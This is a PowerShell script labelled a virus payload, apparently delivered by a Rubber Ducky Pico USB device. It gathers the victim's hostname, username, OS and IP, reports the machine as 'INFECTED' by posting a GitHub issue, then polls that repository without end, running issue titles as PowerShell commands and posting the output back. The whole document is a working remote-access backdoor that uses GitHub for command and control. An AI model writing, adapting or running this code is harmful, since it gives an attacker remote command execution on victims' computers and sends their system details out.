# ===== Virus Payload - GitHub Based =====

$OWNER = "phkong2134-sudo"
$REPO = "virus-vps"
$API = "https://api.github.com/repos/$OWNER/$REPO"
$TOKEN = "[REDACTED]"
$headers = @{ Authorization = "token $TOKEN"; "Content-Type" = "application/json" }

# Quick popup notification
Add-Type -AssemblyName System.Windows.Forms
$notify = New-Object System.Windows.Forms.NotifyIcon
$notify.Icon = [System.Drawing.SystemIcons]::Information
$notify.BalloonTipTitle = "USB Device Detected"
$notify.BalloonTipText = "Rubber Ducky Pico connected. Running payload..."
$notify.Visible = $true
$notify.ShowBalloonTip(3000)
Start-Sleep -Seconds 3
$notify.Visible = $false

# Gather system info
$hostname = $env:COMPUTERNAME
$username = $env:USERNAME
$os = (Get-WmiObject Win32_OperatingSystem).Caption
$ip = (Get-NetIPAddress | Where-Object AddressFamily -eq 'IPv4' | Select-Object -First 1).IPAddress
$time = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

$body = "HOSTNAME=$hostname`nUSER=$username`nOS=$os`nIP=$ip`nTIME=$time`nSTATUS=INFECTED"

# Report to GitHub
try {
    $payload = @{ title = "REPORT: $hostname"; body = $body } | ConvertTo-Json
    Invoke-RestMethod -Uri "$API/issues" -Method POST -Headers $headers -Body $payload
    Write-Host "Report sent to GitHub"
} catch {
    Write-Host "Report failed: $_"
}

# ===== Command Loop =====
Write-Host "Entering command loop..."

while ($true) {
    try {
        $issues = Invoke-RestMethod -Uri "$API/issues?labels=command&state=open&per_page=1" -Headers $headers
        if ($issues -and $issues.Count -gt 0) {
            $cmd = $issues[0].title -replace "^CMD: ", ""
            Write-Host "Executing: $cmd"
            
            # Execute command and capture output
            $output = & powershell -NoProfile -Command $cmd 2>&1 | Out-String
            
            # Send output back to GitHub
            $outputPayload = @{ title = "CMD-OUTPUT: $cmd"; body = $output } | ConvertTo-Json
            Invoke-RestMethod -Uri "$API/issues" -Method POST -Headers $headers -Body $outputPayload
            Write-Host "Command output sent to GitHub"
            
            # Close the command issue
            Invoke-RestMethod -Uri "$API/issues/$($issues[0].number)" -Method PATCH -Headers $headers -Body (@{ state = "closed" } | ConvertTo-Json)
        }
    } catch {
        Write-Host "Poll error: $_"
    }
    
    # Wait 10 seconds between polls
    Start-Sleep -Seconds 10
}